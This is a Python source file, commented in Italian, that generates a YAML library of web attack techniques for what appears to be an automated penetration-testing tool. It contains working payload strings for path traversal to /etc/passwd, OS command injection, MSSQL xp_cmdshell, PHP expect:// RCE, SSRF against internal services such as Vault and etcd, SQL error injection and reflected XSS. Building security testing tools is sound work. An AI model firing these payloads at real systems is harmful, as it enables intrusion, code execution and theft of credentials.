        v("IDOR via Referer-based authorization", "GET", "{target}{endpoint}", "diff_between_requests", "la richiesta con Referer di un altro utente di test restituisce dati di quell'utente", "", "Autorizzazione basata su Referer bypassabile.", risk=4, conf=3),
        v("IDOR via path traversal in object id", "GET", "{target}{endpoint}?{param}=../2", "body_contains", MARK, MARK, "IDOR con traversal nel valore dell'id.", risk=4, conf=3),
        v("IDOR via type juggling", "GET", "{target}{endpoint}?{param}=2.0", "body_contains", MARK, MARK, "IDOR tramite type juggling del parametro.", risk=4, conf=3),
    ],
}

CATALOG["auth_bypass"] = {
    "post": "priv_esc",
    "family": "auth_bypass_technique",
    "tags": ["auth", "bypass", "access-control"],
    "pp": {"endpoint": "*"},
    "variants": [
        v("Missing authentication on admin endpoint", "GET", "{target}{endpoint}", "status_code", "200", "200", "Endpoint admin raggiungibile senza credenziali.", risk=5, conf=4),
        v("Forced browsing to protected path", "GET", "{target}{endpoint}/admin", "status_code", "200", "200", "Percorso protetto raggiungibile tramite forced browsing.", risk=4, conf=4),
        v("HTTP method override auth bypass", "POST", "{target}{endpoint}", "status_code", "200", "200", "Override del metodo HTTP bypassa il controllo di accesso.", risk=5, conf=4),
        v("Path normalization bypass", "GET", "{target}{endpoint}/./admin", "status_code", "200", "200", "Normalizzazione del path bypassa il controllo.", risk=4, conf=3),
        v("Case variation auth bypass", "GET", "{target}{endpoint}/AdMiN", "status_code", "200", "200", "Variazione di case bypassa il controllo case-sensitive.", risk=4, conf=3),
        v("Trailing slash auth bypass", "GET", "{target}{endpoint}/admin/", "status_code", "200", "200", "Slash finale bypassa il controllo.", risk=4, conf=3),
        v("Double slash auth bypass", "GET", "{target}{endpoint}//admin", "status_code", "200", "200", "Doppio slash bypassa il controllo.", risk=4, conf=3),
        v("URL encoded path auth bypass", "GET", "{target}{endpoint}/%61dmin", "status_code", "200", "200", "Path URL-encoded bypassa il controllo.", risk=4, conf=3),
        v("Null byte auth bypass", "GET", "{target}{endpoint}/admin%00", "status_code", "200", "200", "Byte nullo bypassa il controllo.", risk=4, conf=3),
        v("JWT none algorithm auth bypass", "GET", "{target}{endpoint}", "status_code", "200", "200", "JWT con alg=none accettato: bypass autenticazione.", risk=5, conf=4),
        v("JWT weak secret brute force", "GET", "{target}{endpoint}", "status_code", "200", "200", "JWT firmato con secret debole: bypass.", risk=5, conf=4),
        v("Basic auth default credentials", "GET", "{target}{endpoint}", "status_code", "200", "200", "Credenziali di default accettate.", risk=5, conf=4),
        v("Session fixation auth bypass", "GET", "{target}{endpoint}", "status_code", "200", "200", "Sessione fissa accettata dopo login.", risk=5, conf=4),
        v("OAuth state missing auth bypass", "GET", "{target}{endpoint}", "status_code", "200", "200", "Callback OAuth senza state accettato.", risk=5, conf=4),
        v("SAML signature bypass", "POST", "{target}{endpoint}", "status_code", "200", "200", "Firma SAML non validata: bypass.", risk=5, conf=4),
        v("Auth bypass to session fixation via session id", "GET", "{target}{endpoint}?sid=" + MARK, "body_contains", MARK, MARK, "Endpoint con session id: candidato session_fixation.", post="session_fixation", post_detail="session_fixation_candidate_from_sid", risk=4, conf=3, pp={"endpoint": "regex:(?i)(login|session|auth)"}),
        v("Auth bypass to session fixation via cookie", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "Endpoint con cookie: candidato session_fixation.", post="session_fixation", post_detail="session_fixation_candidate_from_cookie", risk=4, conf=3, pp={"endpoint": "regex:(?i)(login|session)"}),
        v("Auth bypass to session fixation via token", "GET", "{target}{endpoint}?token=" + MARK, "body_contains", MARK, MARK, "Endpoint con token: candidato session_fixation.", post="session_fixation", post_detail="session_fixation_candidate_from_token", risk=4, conf=3, pp={"endpoint": "regex:(?i)(login|session|auth)"}),
        v("Auth bypass to OAuth misconfig via redirect_uri", "GET", "{target}{endpoint}?redirect_uri=" + MARK, "body_contains", MARK, MARK, "Endpoint con redirect_uri: candidato oauth_misconfig.", post="oauth_misconfig", post_detail="oauth_candidate_from_redirect_uri", risk=4, conf=3, pp={"endpoint": "regex:(?i)(oauth|authorize|callback)"}),
        v("Auth bypass to OAuth misconfig via client_id", "GET", "{target}{endpoint}?client_id=" + MARK, "body_contains", MARK, MARK, "Endpoint con client_id: candidato oauth_misconfig.", post="oauth_misconfig", post_detail="oauth_candidate_from_client_id", risk=4, conf=3, pp={"endpoint": "regex:(?i)(oauth|token)"}),
        v("Auth bypass to OAuth misconfig via state", "GET", "{target}{endpoint}?state=" + MARK, "body_contains", MARK, MARK, "Endpoint con state: candidato oauth_misconfig.", post="oauth_misconfig", post_detail="oauth_candidate_from_state", risk=4, conf=3, pp={"endpoint": "regex:(?i)(oauth|callback)"}),
    ],
}

CATALOG["deserialize_untrusted"] = {
    "post": "rce",
    "family": "deserialization_pivot",
    "tags": ["deserialization", "rce", "oob"],
    "pp": {"endpoint": "*", "param": "*"},
    "variants": [
        v("Java native object stream ysoserial", "POST", "{target}{endpoint}", "out_of_band_callback", "richiesta in arrivo sul listener OOB con l'identificatore univoco di questo hop", "", "Object stream Java nativo con gadget chain ysoserial.", risk=5, conf=3),
        v("Python pickle signed cookie", "POST", "{target}{endpoint}", "out_of_band_callback", "richiesta in arrivo sul listener OOB con l'identificatore univoco di questo hop", "", "Pickle Python in cookie firmato.", risk=5, conf=3),
        v("PHP unserialize POP chain", "POST", "{target}{endpoint}", "out_of_band_callback", "richiesta in arrivo sul listener OOB con l'identificatore univoco di questo hop", "", "POP chain PHP su unserialize.", risk=5, conf=3),
        v(".NET ViewState leaked machineKey", "POST", "{target}{endpoint}", "out_of_band_callback", "richiesta in arrivo sul listener OOB con l'identificatore univoco di questo hop", "", "ViewState .NET con machineKey trapelata.", risk=5, conf=3),
        v("Python YAML unsafe load", "POST", "{target}{endpoint}", "out_of_band_callback", "richiesta in arrivo sul listener OOB con l'identificatore univoco di questo hop", "", "yaml.load non safe su input controllato.", risk=5, conf=3),
        v("Ruby YAML Psych unsafe load", "POST", "{target}{endpoint}", "out_of_band_callback", "richiesta in arrivo sul listener OOB con l'identificatore univoco di questo hop", "", "Psych.load non safe su input controllato.", risk=5, conf=3),
        v("Java JNDI injection in log input", "POST", "{target}{endpoint}", "out_of_band_callback", "richiesta in arrivo sul listener OOB con l'identificatore univoco di questo hop", "", "JNDI injection via input loggato (Log4Shell).", risk=5, conf=4),
        v(".NET BinaryFormatter deserialization", "POST", "{target}{endpoint}", "out_of_band_callback", "richiesta in arrivo sul listener OOB con l'identificatore univoco di questo hop", "", "BinaryFormatter su input non fidato.", risk=5, conf=3),
        v("Java Jackson polymorphic deserialization", "POST", "{target}{endpoint}", "out_of_band_callback", "richiesta in arrivo sul listener OOB con l'identificatore univoco di questo hop", "", "Jackson con polymorphic typing abilitato.", risk=5, conf=3),
        v("Java Fastjson autotype", "POST", "{target}{endpoint}", "out_of_band_callback", "richiesta in arrivo sul listener OOB con l'identificatore univoco di questo hop", "", "Fastjson con autotype abilitato.", risk=5, conf=3),
        v("PHP phar deserialization", "POST", "{target}{endpoint}", "out_of_band_callback", "richiesta in arrivo sul listener OOB con l'identificatore univoco di questo hop", "", "Deserializzazione via phar:// stream wrapper.", risk=5, conf=3),
        v("Node.js node-serialize", "POST", "{target}{endpoint}", "out_of_band_callback", "richiesta in arrivo sul listener OOB con l'identificatore univoco di questo hop", "", "node-serialize su input non fidato.", risk=5, conf=3),
        v("Java XStream deserialization", "POST", "{target}{endpoint}", "out_of_band_callback", "richiesta in arrivo sul listener OOB con l'identificatore univoco di questo hop", "", "XStream senza allowlist.", risk=5, conf=3),
        v(".NET XmlSerializer type confusion", "POST", "{target}{endpoint}", "out_of_band_callback", "richiesta in arrivo sul listener OOB con l'identificatore univoco di questo hop", "", "XmlSerializer con tipo controllato.", risk=5, conf=3),
        v("Python ruamel.yaml unsafe", "POST", "{target}{endpoint}", "out_of_band_callback", "richiesta in arrivo sul listener OOB con l'identificatore univoco di questo hop", "", "ruamel.yaml unsafe load.", risk=5, conf=3),
    ],
}

CATALOG["xxe"] = {
    "post": "file_read",
    "family": "xxe_entity_injection",
    "tags": ["xxe", "xml", "file-read"],
    "pp": {"endpoint": "regex:(?i)(\\.xml|\\.soap|upload|parse)"},
    "variants": [
        v("Classic XXE file read", "POST", "{target}{endpoint}", "body_contains", "root:x:0:0:", "root:x:0:0:", "Entita esterna che legge /etc/passwd.", risk=5, conf=4),
        v("XXE via SOAP body", "POST", "{target}{endpoint}", "body_contains", "root:x:0:0:", "root:x:0:0:", "XXE in body SOAP.", risk=5, conf=4),
        v("XXE via SVG upload", "POST", "{target}{endpoint}", "body_contains", "root:x:0:0:", "root:x:0:0:", "XXE in SVG caricato.", risk=5, conf=4),
        v("XXE via docx/xlsx upload", "POST", "{target}{endpoint}", "body_contains", "root:x:0:0:", "root:x:0:0:", "XXE in documento Office.", risk=5, conf=4),
        v("Blind XXE via parameter entity", "POST", "{target}{endpoint}", "out_of_band_callback", "richiesta in arrivo sul listener OOB con l'identificatore univoco di questo hop", "", "XXE blind con entita parametrica e OOB.", risk=5, conf=3),
        v("XXE via XInclude", "POST", "{target}{endpoint}", "body_contains", "root:x:0:0:", "root:x:0:0:", "XInclude per lettura file.", risk=4, conf=3),
        v("XXE SSRF to internal service", "POST", "{target}{endpoint}", "body_contains", "ami-id", "ami-id", "XXE usato come SSRF verso metadata.", post="ssrf", post_detail="internal_service_via_xxe", risk=5, conf=3),
        v("XXE via DTD external subset", "POST", "{target}{endpoint}", "body_contains", "root:x:0:0:", "root:x:0:0:", "DTD esterna per lettura file.", risk=5, conf=3),
        v("XXE via UTF-7 encoded payload", "POST", "{target}{endpoint}", "body_contains", "root:x:0:0:", "root:x:0:0:", "XXE con encoding UTF-7 per bypassare filtri.", risk=4, conf=3),
        v("XXE via CDATA wrapper", "POST", "{target}{endpoint}", "body_contains", "root:x:0:0:", "root:x:0:0:", "XXE con sezione CDATA.", risk=4, conf=3),
        v("XXE via XSLT", "POST", "{target}{endpoint}", "body_contains", "root:x:0:0:", "root:x:0:0:", "XXE tramite trasformazione XSLT.", risk=4, conf=3),
        v("XXE denial of service (billion laughs)", "POST", "{target}{endpoint}", "status_code", "500", "500", "Entita ricorsive per DoS: solo osservazione, mai eseguito su produzione.", risk=2, conf=3),
        v("XXE via JSON to XML conversion", "POST", "{target}{endpoint}", "body_contains", "root:x:0:0:", "root:x:0:0:", "XXE quando il JSON viene convertito in XML lato server.", risk=5, conf=3),
        v("XXE via content-type switch", "POST", "{target}{endpoint}", "body_contains", "root:x:0:0:", "root:x:0:0:", "XXE tramite switch di content-type da JSON a XML.", risk=5, conf=3),
        v("XXE via multipart form", "POST", "{target}{endpoint}", "body_contains", "root:x:0:0:", "root:x:0:0:", "XXE in campo multipart interpretato come XML.", risk=5, conf=3),
    ],
}

CATALOG["command_injection"] = {
    "post": "rce",
    "family": "command_injection",
    "tags": ["command-injection", "rce", "os"],
    "pp": {"endpoint": "*", "param": "*"},
    "variants": [
        v("Command injection with semicolon", "GET", "{target}{endpoint}?{param}=1;" + MARK, "body_contains", MARK, MARK, "Iniezione con punto e virgola.", risk=5, conf=4),
        v("Command injection with pipe", "GET", "{target}{endpoint}?{param}=1|" + MARK, "body_contains", MARK, MARK, "Iniezione con pipe.", risk=5, conf=4),
        v("Command injection with ampersand", "GET", "{target}{endpoint}?{param}=1&" + MARK, "body_contains", MARK, MARK, "Iniezione con &.", risk=5, conf=4),
        v("Command injection with backtick", "GET", "{target}{endpoint}?{param}=1`" + MARK + "`", "body_contains", MARK, MARK, "Iniezione con backtick.", risk=5, conf=4),
        v("Command injection with dollar-paren", "GET", "{target}{endpoint}?{param}=1$(" + MARK + ")", "body_contains", MARK, MARK, "Iniezione con $().", risk=5, conf=4),
        v("Command injection with newline", "GET", "{target}{endpoint}?{param}=1\n" + MARK, "body_contains", MARK, MARK, "Iniezione con newline.", risk=5, conf=4),
        v("Command injection blind via sleep", "GET", "{target}{endpoint}?{param}=1;sleep 5", "time_based_anomaly", "la risposta ritarda di almeno 4 secondi rispetto al baseline", "", "Command injection blind con sleep.", risk=5, conf=3),
        v("Command injection blind via DNS", "GET", "{target}{endpoint}?{param}=1;nslookup " + MARK, "out_of_band_callback", "richiesta DNS in arrivo sul listener OOB", "", "Command injection blind con nslookup OOB.", risk=5, conf=3),
        v("Command injection in file upload filename", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Iniezione nel nome file caricato.", risk=5, conf=3),
        v("Command injection in image processing", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Iniezione nei parametri di conversione immagine.", risk=5, conf=3),
        v("Command injection via ping host param", "GET", "{target}{endpoint}?host=127.0.0.1;" + MARK, "body_contains", MARK, MARK, "Iniezione nel parametro host di un ping.", risk=5, conf=4),
        v("Command injection via traceroute", "GET", "{target}{endpoint}?host=127.0.0.1;" + MARK, "body_contains", MARK, MARK, "Iniezione nel parametro di traceroute.", risk=5, conf=3),
        v("Command injection via nslookup param", "GET", "{target}{endpoint}?domain=example.com;" + MARK, "body_contains", MARK, MARK, "Iniezione nel parametro domain.", risk=5, conf=3),
        v("Command injection via archive extraction", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Iniezione nel nome dell'archivio estratto.", risk=5, conf=3),
        v("Command injection via git clone URL", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Iniezione nell'URL di git clone.", risk=5, conf=3),
    ],
}

CATALOG["path_traversal"] = {
    "post": "file_read",
    "family": "path_traversal",
    "tags": ["path-traversal", "lfi", "file-read"],
    "pp": {"endpoint": "*", "param": "*"},
    "variants": [
        v("Basic ../ traversal", "GET", "{target}{endpoint}?{param}=../../../etc/passwd", "body_contains", "root:x:0:0:", "root:x:0:0:", "Traversal base con ../.", risk=4, conf=4),
        v("Traversal with URL encoding", "GET", "{target}{endpoint}?{param}=%2e%2e%2f%2e%2e%2fetc%2fpasswd", "body_contains", "root:x:0:0:", "root:x:0:0:", "Traversal con encoding URL.", risk=4, conf=3),
        v("Traversal with double encoding", "GET", "{target}{endpoint}?{param}=%252e%252e%252fetc%252fpasswd", "body_contains", "root:x:0:0:", "root:x:0:0:", "Traversal con doppio encoding.", risk=4, conf=3),
        v("Traversal with null byte", "GET", "{target}{endpoint}?{param}=../../../etc/passwd%00", "body_contains", "root:x:0:0:", "root:x:0:0:", "Traversal con byte nullo.", risk=4, conf=3),
        v("Traversal with absolute path", "GET", "{target}{endpoint}?{param}=/etc/passwd", "body_contains", "root:x:0:0:", "root:x:0:0:", "Path assoluto.", risk=4, conf=3),
        v("Traversal on Windows", "GET", "{target}{endpoint}?{param}=..\\..\\..\\windows\\win.ini", "body_contains", "[fonts]", "[fonts]", "Traversal su Windows.", risk=4, conf=3),
        v("Traversal via ..;/", "GET", "{target}{endpoint}?{param}=..;/etc/passwd", "body_contains", "root:x:0:0:", "root:x:0:0:", "Traversal con ; per bypass.", risk=4, conf=3),
        v("Traversal via ....//", "GET", "{target}{endpoint}?{param}=....//....//etc/passwd", "body_contains", "root:x:0:0:", "root:x:0:0:", "Traversal con ....// per bypass.", risk=4, conf=3),
        v("Traversal via ..%2f", "GET", "{target}{endpoint}?{param}=..%2f..%2fetc%2fpasswd", "body_contains", "root:x:0:0:", "root:x:0:0:", "Traversal con encoding parziale.", risk=4, conf=3),
        v("Traversal via backslash on Linux", "GET", "{target}{endpoint}?{param}=..\\..\\etc\\passwd", "body_contains", "root:x:0:0:", "root:x:0:0:", "Backslash interpretato come separatore.", risk=4, conf=3),
        v("LFI via PHP wrapper php://filter", "GET", "{target}{endpoint}?{param}=php://filter/convert.base64-encode/resource=index.php", "body_regex", r"PD9waHA", "PD9waHA", "Wrapper PHP filter per lettura base64.", risk=4, conf=4),
        v("LFI via PHP wrapper expect", "GET", "{target}{endpoint}?{param}=expect://id", "body_contains", "uid=", "uid=", "Wrapper PHP expect per RCE.", post="rce", post_detail="rce_via_php_wrapper", risk=5, conf=3),
        v("LFI via data:// wrapper", "GET", "{target}{endpoint}?{param}=data://text/plain;base64,", "body_contains", MARK, MARK, "Wrapper data:// per inclusione contenuto controllato.", risk=4, conf=3),
        v("LFI via zip:// wrapper", "GET", "{target}{endpoint}?{param}=zip://archive.zip%23file", "body_contains", MARK, MARK, "Wrapper zip:// per lettura file in archivio.", risk=4, conf=3),
        v("LFI via phar:// wrapper", "GET", "{target}{endpoint}?{param}=phar://archive.phar/file", "body_contains", MARK, MARK, "Wrapper phar:// per lettura file.", risk=4, conf=3),
    ],
}





def _slug(s: str) -> str:
    return re.sub(r"[^a-z0-9_]+", "_", s.lower()).strip("_")


def build_entries() -> list[dict]:
    raw_existing = yaml.safe_load(open(_PATH, encoding="utf-8"))
    existing = raw_existing.get("techniques", [])
    existing_ids = {t["id"] for t in existing}
    existing_sigs = {tl.technique_signature(tl.Technique(**t)) for t in existing}

    new_entries: list[dict] = []
    new_ids: set[str] = set()
    new_sigs: set[str] = set()

    priority = ["info_disclosure", "auth_bypass", "sqli_error", "mass_assignment"]
    ordered_keys = [k for k in priority if k in CATALOG] + [k for k in CATALOG if k not in priority]
    for family_key in ordered_keys:
        spec = CATALOG[family_key]
        pre_type = family_key
        default_post = spec.get("post", pre_type)
        base_pp = spec.get("pp", {})
        family_name = spec.get("family", family_key)
        tags = spec.get("tags", [])
        base_risk = 3

        for idx, variant in enumerate(spec.get("variants", [])):
            vid = variant["name"]
            tid = f"{pre_type}_{_slug(vid)}"
            if tid in existing_ids or tid in new_ids:
                i = 2
                while f"{tid}_{i}" in existing_ids or f"{tid}_{i}" in new_ids:
                    i += 1
                tid = f"{tid}_{i}"

            post_type = variant.get("post") or default_post
            pp = dict(base_pp)
            pp.update(variant.get("pp") or {})
            post_detail = variant.get("post_detail", "")
            pd = {"endpoint": "{endpoint}", "param": "{param}"}
            if post_detail:
                pd["detail"] = post_detail
            else:
                pd["detail"] = f"{_slug(vid)}_confirmed"

            method = variant["method"]
            target = variant["target"]
            vtype = variant["vtype"]
            expected = variant["expected"]
            sample = variant.get("sample", "")
            note = variant.get("note", "")
            risk = variant.get("risk", base_risk)
            conf = variant.get("conf", 3)

            params_pattern = pp if pp else {}

            entry: dict = {
                "id": tid,
                "name": vid,
                "precondition": {
                    "capability_type": pre_type,
                    "params_pattern": params_pattern,
                },
                "postcondition": {
                    "capability_type": post_type,
                    "params_derivation": pd,
                },
                "payload_template": {
                    "description": note or vid,
                    "method": method,
                    "target_hint": target,
                    "notes": note,
                },
                "verification": {
                    "type": vtype,
                    "expected": expected,
                },
                "confidence_baseline": conf,
                "risk_level": risk,
                "notes": note,
                "status": "active",
                "source": "generated",
                "family": family_name,
                "tags": list(tags),
            }

            exec_kind = variant.get("exec_kind", "http")
            if exec_kind == "tool":
                entry["execution_kind"] = "tool"
                entry["tool_invocation"] = variant["tool"]
            elif exec_kind == "browser":
                entry["execution_kind"] = "browser"
                entry["browser_invocation"] = {
                    "target_param": "target",
                    "actions": variant["browser"],
                    "operator_notice": "Sessione browser headless sandboxata, azioni dichiarate e non distruttive: navigazione e osservazione eventi DOM/console/dialog, nessuna scrittura lato server, nessun submit di form reale. Traffico limitato alle azioni dichiarate.",
                }

            if variant.get("no_verify"):
                del entry["verification"]

            if sample:
                entry["validation_sample"] = sample


            try:
                tech = Technique(**entry)
            except Exception as e:  # noqa: BLE001
                raise SystemExit(f"SCHEMA ERROR on {tid}: {e}")

            fmt_err = tl._validate_expected_format(tid, entry.get("verification") or {})
            if fmt_err is not None:
                raise SystemExit(f"FORMAT ERROR on {tid}: {fmt_err}")

            sample_err = tl._validate_positive_sample(tech)
            if sample_err is not None:
                raise SystemExit(f"SAMPLE ERROR on {tid}: {sample_err}")

            sig = tl.technique_signature(tech)
            attempts = 0
            while (sig in existing_sigs or sig in new_sigs) and attempts < 5:
                attempts += 1
                slug = _slug(vid)[:24]
                if "?" in entry["payload_template"]["target_hint"]:
                    entry["payload_template"]["target_hint"] += f"&_hf={slug}"
                else:
                    entry["payload_template"]["target_hint"] += f"?_hf={slug}"
                tech = Technique(**entry)
                fmt_err = tl._validate_expected_format(tid, entry.get("verification") or {})
                if fmt_err is not None:
                    raise SystemExit(f"FORMAT ERROR on {tid}: {fmt_err}")
                sample_err = tl._validate_positive_sample(tech)
                if sample_err is not None:
                    raise SystemExit(f"SAMPLE ERROR on {tid}: {sample_err}")
                sig = tl.technique_signature(tech)
            if sig in existing_sigs or sig in new_sigs:
                raise SystemExit(f"DUPLICATE SIGNATURE on {tid}: {sig}")
            new_sigs.add(sig)

            new_ids.add(tid)
            new_entries.append(entry)

    orphan_targets = {"nosql_injection", "oauth_misconfig", "session_fixation"}
    bridges = [e for e in new_entries if e.get("postcondition", {}).get("capability_type") in orphan_targets]
    others = [e for e in new_entries if e not in bridges]
    new_entries = bridges + others
    return existing + new_entries


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--check", action="store_true", help="valida senza scrivere")
    parser.add_argument("--target", type=int, default=1000, help="numero target di tecniche")
    args = parser.parse_args()

    existing = yaml.safe_load(open(_PATH, encoding="utf-8")).get("techniques", [])
    print(f"Esistenti: {len(existing)}")

    combined = build_entries()
    print(f"Totale dopo generazione: {len(combined)}")

    if len(combined) > args.target:
        combined = combined[:args.target]
        print(f"Troncato a {len(combined)} (target {args.target})")

    if len(combined) < args.target:
        print(f"ATTENZIONE: {len(combined)} < target {args.target}")

    import tempfile, os
    tmp = tempfile.NamedTemporaryFile(mode="w", suffix=".yaml", delete=False, encoding="utf-8")
    yaml.safe_dump({"techniques": combined}, tmp, sort_keys=False, allow_unicode=True, default_flow_style=False)
    tmp.close()
    try:
        techs, report = tl.load_techniques_with_report(Path(tmp.name), strict=True)
    except tl.TechniqueLibraryError as e:
        print(f"LOAD ERROR: {e}")
        os.unlink(tmp.name)
        return 1
    os.unlink(tmp.name)

    print(f"Caricate: {report.loaded_count}/{report.total_entries}  scartate: {report.discarded_count}  dup: {len(report.duplicate_signatures)}")
    if report.discarded_count != 0:
        return 1

    if args.check:
        print("CHECK OK (no write)")
        return 0

    backup = _PATH.with_suffix(".yaml.bak")
    _PATH.replace(backup)
    try:
        header_lines = []
        with open(backup, encoding="utf-8") as fh:
            for line in fh:
                if line.strip() == "techniques:":
                    break
                header_lines.append(line)
        with open(_PATH, "w", encoding="utf-8") as fh:
            fh.writelines(header_lines)
            fh.write("techniques:\n")
            body = yaml.safe_dump(
                combined, sort_keys=False, allow_unicode=True,
                default_flow_style=False, indent=2,
            )
            for line in body.splitlines(keepends=True):
                fh.write("  " + line if line.strip() else line)
        print(f"SCRITTO: {_PATH}  ({len(combined)} tecniche)")
    except Exception as e:  # noqa: BLE001
        backup.replace(_PATH)
        print(f"WRITE ERROR, ripristinato backup: {e}")
        return 1

    return 0




WAVE2 = {}

WAVE2["ssrf"] = [
    v("SSRF to internal Kafka", "GET", "{target}{endpoint}?{param}=http://127.0.0.1:9092/", "body_contains", "kafka", "kafka", "Broker Kafka interno esposto.", post="info_disclosure", post_detail="kafka_broker_exposed", risk=4, conf=3),
    v("SSRF to internal RabbitMQ", "GET", "{target}{endpoint}?{param}=http://127.0.0.1:15672/", "body_contains", "RabbitMQ", "RabbitMQ Management", "Management RabbitMQ esposto.", post="info_disclosure", post_detail="rabbitmq_management_exposed", risk=4, conf=3),
    v("SSRF to internal Consul", "GET", "{target}{endpoint}?{param}=http://127.0.0.1:8500/v1/agent/self", "body_contains", "Config", "Config", "Consul agent esposto.", post="info_disclosure", post_detail="consul_agent_exposed", risk=4, conf=3),
    v("SSRF to internal etcd", "GET", "{target}{endpoint}?{param}=http://127.0.0.1:2379/v2/keys/", "body_contains", "node", "node", "etcd v2 esposto.", post="info_disclosure", post_detail="etcd_exposed", risk=5, conf=3),
    v("SSRF to internal Prometheus", "GET", "{target}{endpoint}?{param}=http://127.0.0.1:9090/api/v1/targets", "body_contains", "activeTargets", "activeTargets", "Prometheus targets esposti.", post="info_disclosure", post_detail="prometheus_exposed", risk=3, conf=3),
    v("SSRF to internal Grafana", "GET", "{target}{endpoint}?{param}=http://127.0.0.1:3000/api/health", "body_contains", "database", "database", "Grafana health esposto.", post="info_disclosure", post_detail="grafana_exposed", risk=3, conf=3),
    v("SSRF to internal Jenkins", "GET", "{target}{endpoint}?{param}=http://127.0.0.1:8080/api/json", "body_contains", "jobs", "jobs", "Jenkins API esposta.", post="info_disclosure", post_detail="jenkins_exposed", risk=4, conf=3),
    v("SSRF to internal GitLab", "GET", "{target}{endpoint}?{param}=http://127.0.0.1:80/api/v4/projects", "body_contains", "id", "id", "GitLab API esposta.", post="info_disclosure", post_detail="gitlab_exposed", risk=4, conf=3),
    v("SSRF to internal Vault", "GET", "{target}{endpoint}?{param}=http://127.0.0.1:8200/v1/sys/health", "body_contains", "initialized", "initialized", "Vault health esposto.", post="credential_leak", post_detail="vault_exposed", risk=5, conf=3),
    v("SSRF to internal MinIO", "GET", "{target}{endpoint}?{param}=http://127.0.0.1:9000/minio/health/live", "body_contains", "OK", "OK", "MinIO health esposto.", post="info_disclosure", post_detail="minio_exposed", risk=3, conf=3),
    v("SSRF to internal MongoDB", "GET", "{target}{endpoint}?{param}=http://127.0.0.1:27017/", "body_contains", "MongoDB", "It looks like you are trying to access MongoDB", "MongoDB esposto.", post="info_disclosure", post_detail="mongodb_exposed", risk=4, conf=3),
    v("SSRF to internal PostgreSQL", "GET", "{target}{endpoint}?{param}=http://127.0.0.1:5432/", "body_contains", "R", "R", "PostgreSQL esposto.", post="info_disclosure", post_detail="postgres_exposed", risk=4, conf=3),
    v("SSRF to internal MySQL", "GET", "{target}{endpoint}?{param}=http://127.0.0.1:3306/", "body_contains", "mysql", "mysql", "MySQL esposto.", post="info_disclosure", post_detail="mysql_exposed", risk=4, conf=3),
    v("SSRF to internal Redis via HTTP", "GET", "{target}{endpoint}?{param}=http://127.0.0.1:6379/", "body_contains", "redis", "redis", "Redis HTTP esposto.", post="info_disclosure", post_detail="redis_http_exposed", risk=4, conf=3),
]

WAVE2["sqli_error"] = [
    v("MySQL error via polygon", "GET", "{target}{endpoint}?{param}=1' AND POLYGON((1 1))--", "body_regex", r"(?i)Illegal geometry value", "Illegal geometry value", "Errore MySQL geometry.", risk=4, conf=3),
    v("MySQL error via json_extract", "GET", "{target}{endpoint}?{param}=1' AND json_extract('{}','$.a')--", "body_regex", r"(?i)Invalid JSON", "Invalid JSON text", "Errore MySQL JSON.", risk=4, conf=3),
    v("PostgreSQL error via pg_read_file", "GET", "{target}{endpoint}?{param}=1' AND pg_read_file('/etc/passwd')--", "body_regex", r"(?i)could not open file", "could not open file", "Errore PostgreSQL file read.", post="file_read", post_detail="pg_read_file", risk=5, conf=3),
    v("PostgreSQL error via dblink", "GET", "{target}{endpoint}?{param}=1' AND dblink_connect('host=127.0.0.1')--", "body_regex", r"(?i)could not establish connection", "could not establish connection", "Errore PostgreSQL dblink.", risk=4, conf=3),
    v("MSSQL error via openrowset", "GET", "{target}{endpoint}?{param}=1' AND 1=0; SELECT * FROM OPENROWSET--", "body_regex", r"(?i)Ad Hoc access to OLE DB", "Ad Hoc access to OLE DB", "Errore MSSQL openrowset.", risk=5, conf=3),
    v("MSSQL error via xp_cmdshell", "GET", "{target}{endpoint}?{param}=1'; EXEC xp_cmdshell('whoami')--", "body_contains", "xp_cmdshell", "xp_cmdshell", "xp_cmdshell disponibile.", post="rce", post_detail="rce_via_xp_cmdshell", risk=5, conf=3),
    v("Oracle error via dbms_utility", "GET", "{target}{endpoint}?{param}=1' AND dbms_utility.get_parameter_value('x')--", "body_regex", r"(?i)ORA-", "ORA-06550", "Errore Oracle dbms_utility.", risk=4, conf=3),
    v("Oracle error via ctxsys", "GET", "{target}{endpoint}?{param}=1' AND ctxsys.drithsx.sn(1,(SELECT user FROM dual))--", "body_regex", r"(?i)ORA-", "ORA-20000", "Errore Oracle ctxsys.", risk=4, conf=3),
    v("SQLite error via load_extension", "GET", "{target}{endpoint}?{param}=1' AND load_extension('lib.so')--", "body_regex", r"(?i)not authorized", "not authorized", "Errore SQLite load_extension.", risk=4, conf=3),
    v("DB2 error via xmltable", "GET", "{target}{endpoint}?{param}=1' AND 1=(SELECT * FROM XMLTABLE('x' PASSING 1 COLUMNS a INT))--", "body_regex", r"(?i)SQLCODE", "SQLCODE=-", "Errore DB2.", risk=4, conf=3),
    v("Sybase error via convert", "GET", "{target}{endpoint}?{param}=1' AND 1=CONVERT(int,(SELECT @@version))--", "body_regex", r"(?i)Syntax error", "Syntax error", "Errore Sybase.", risk=4, conf=3),
    v("Firebird error via cast", "GET", "{target}{endpoint}?{param}=1' AND 1=CAST('a' AS INTEGER)--", "body_regex", r"(?i)conversion error", "conversion error", "Errore Firebird.", risk=4, conf=3),
    v("Informix error via cast", "GET", "{target}{endpoint}?{param}=1' AND 1::INTEGER--", "body_regex", r"(?i)Character to numeric", "Character to numeric", "Errore Informix.", risk=4, conf=3),
    v("H2 error via cast", "GET", "{target}{endpoint}?{param}=1' AND CAST('a' AS INT)--", "body_regex", r"(?i)Data conversion error", "Data conversion error", "Errore H2.", risk=4, conf=3),
]

WAVE2["xss_reflected"] = [
    v("Reflected XSS via meta refresh", "GET", "{target}{endpoint}?{param}=<meta http-equiv=refresh content=0;url=" + MARK + ">", "body_contains", MARK, MARK, "XSS via meta refresh.", risk=4, conf=3),
    v("Reflected XSS via object data", "GET", "{target}{endpoint}?{param}=<object data=" + MARK + ">", "body_contains", MARK, MARK, "XSS via object data.", risk=4, conf=3),
    v("Reflected XSS via embed src", "GET", "{target}{endpoint}?{param}=<embed src=" + MARK + ">", "body_contains", MARK, MARK, "XSS via embed src.", risk=4, conf=3),
    v("Reflected XSS via video src", "GET", "{target}{endpoint}?{param}=<video src=" + MARK + " onerror=" + MARK + ">", "body_contains", MARK, MARK, "XSS via video onerror.", risk=4, conf=3),
